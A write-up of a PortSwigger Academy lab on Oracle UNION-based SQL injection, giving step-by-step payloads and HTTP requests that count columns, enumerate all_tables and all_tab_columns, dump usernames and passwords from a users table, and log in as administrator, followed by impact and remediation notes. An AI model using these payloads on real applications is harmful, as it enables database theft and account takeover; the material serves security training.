# Lab: SQL injection attack, listing the database contents on Oracle
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection


---

## Lab Description
The application contains an SQL injection vulnerability (using Oracle) in its product category filter. When a user selects a category, the backend executes an SQL query to retrieve items without validating input or using Parameterized Queries. The objective is to perform an SQL injection UNION attack to retrieve the usernames and passwords of all users (with unknown table and column names).

---

## 1. Analysis
- **Vulnerable Parameter:** `category` (GET `/filter?category=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'Gifts' ...;
  ```
- **Detection:**
  - Sending a single quote (`'`) breaks the query syntax and triggers an HTTP `500 Internal Server Error`.
  - Appending a comment sequence (`'-- -`) neutralizes the remainder of the query and returns an HTTP `200 OK`, confirming that the input is concatenated directly into the SQL query without proper sanitization.

---

## 2. Exploitation

### Step 1: Breaking the query structure
- **Request:**
  ```http
  GET /filter?category=C' HTTP/2
  ```
- **Result:** The server returns `500 Internal Server Error`, confirming an unhandled SQL syntax error caused by the unbalanced single quote.

![Step 1](images/step1.png)

### Step 2: Neutralizing the query with SQL comments
- **Request:**
  ```http
  GET /filter?category=C'--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`. The comment characters successfully discarded the rest of the original query, confirming we have control over the SQL execution flow.

![Step 2](images/step2.png)

### Step 3: Injecting ORDER BY payloads to determine the number of columns
- **Payload:** `C'+ORDER+BY+1--+-` (incrementing 1, 2, 3, ...)
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' ORDER BY 1 -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+ORDER+BY+1--+- HTTP/2
  ```
- **Result:** The `ORDER BY` clause sorts results by the specified column index. Testing incrementally, payloads with `ORDER BY 1` and `ORDER BY 2` both returned `200 OK`. However, `ORDER BY 3` returned `500 Internal Server Error` (out of range). This confirms that the original query returns exactly **2 columns**.

![Step 3](images/step3.png)

### Step 4: Determining which column can contain string data
Since Step 3 confirmed that the original query returns 2 columns, we test both columns with the string `'A'` to confirm whether they can both be used to retrieve string values.
- **Payload:** `C'+UNION+SELECT+'A','A'+FROM+DUAL--+-` 
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+'A','A'+FROM+DUAL--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`, confirming that both columns can hold string data.

![Step 4](images/step4.png)

### Step 5: Determining which table stores user accounts in the database
Step 4 confirmed that both columns can hold string data. In this step, we identify which table stores user accounts by querying `TABLE_NAME` from `all_tables` (Oracle syntax).
- **Payload:** `C'+UNION+SELECT+TABLE_NAME,'A'+FROM+all_tables--+-` 

- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+TABLE_NAME,'A'+FROM+all_tables--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and returns a list of table names in the database. Searching for keywords like `users` or `accounts`, we identify a table called `USERS_FPTNOY` that likely stores user credentials.
- **Extracted Table Names (Sample):**
  - SYSTEM_PRIVILEGE_MAP
  - USERS_FPTNOY
  - TABLE_PRIVILEGE_MAP
  - WRI$_ADV_ASA_RECO_DATA
  - ...

![Step 5](images/step5.png)

### Step 6: Listing the columns in the `USERS_FPTNOY` table
In Step 5, we identified the `USERS_FPTNOY` table. In this step, we enumerate its columns by querying `COLUMN_NAME` from `all_tab_columns` to find where usernames and passwords are stored (Oracle syntax).

- **Payload:** `C'+UNION+SELECT+COLUMN_NAME,'a'+FROM+all_tab_columns+WHERE+table_name='USERS_FPTNOY'--+-` 

- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+COLUMN_NAME,'a'+FROM+all_tab_columns+WHERE+table_name='USERS_FPTNOY'--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and displays the column list: `USERNAME_NOEMSX`, `EMAIL`, and `PASSWORD_QPUUGF`. This confirms that `USERS_FPTNOY` contains user accounts, with `USERNAME_NOEMSX` and `PASSWORD_QPUUGF` storing the credentials.

![Step 6](images/step6.png)

### Step 7: Retrieving usernames and passwords (Final Payload)
We have already identified both the table name (`USERS_FPTNOY`) and column names (`USERNAME_NOEMSX`, `PASSWORD_QPUUGF`), so now we can extract all usernames and passwords.
- **Payload:** `C'+UNION+SELECT+USERNAME_NOEMSX,PASSWORD_QPUUGF+FROM+USERS_FPTNOY--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+USERNAME_NOEMSX,PASSWORD_QPUUGF+FROM+USERS_FPTNOY--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and returns 3 accounts along with their associated passwords.
- **Extracted Credentials:**
  - `administrator` : `e8sx1lyhwx9vw4twz71a`
  - `carlos` : `pprmtjswnxrbse4zsc3t`
  - `wiener` : `gfqs3k7tvd2to3lowwwn`


![Step 7](images/step7.png)

### Step 8: Logging in as the administrator
Navigate to `/login` and submit the credentials retrieved in Step 7 (`administrator` / `e8sx1lyhwx9vw4twz71a`).
- **Result:** Successfully authenticated as the `administrator` user, and the lab is solved.

![Step 8](images/step8.png)

---

## 3. Impact
- **Database Schema Exposure:** By querying `all_tables` and `all_tab_columns`, an attacker can map the entire database structure, uncovering hidden or dynamically generated table and column names.
- **Administrative Account Takeover:** An attacker can retrieve credentials from the discovered user tables and log in as `administrator`, gaining full control over the application.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries instead of string concatenation to ensure user input is always treated strictly as literal data, never as executable SQL commands.
- **Input Validation:** Enforce an allow-list on the `category` parameter to accept only valid, pre-defined values before processing the query.
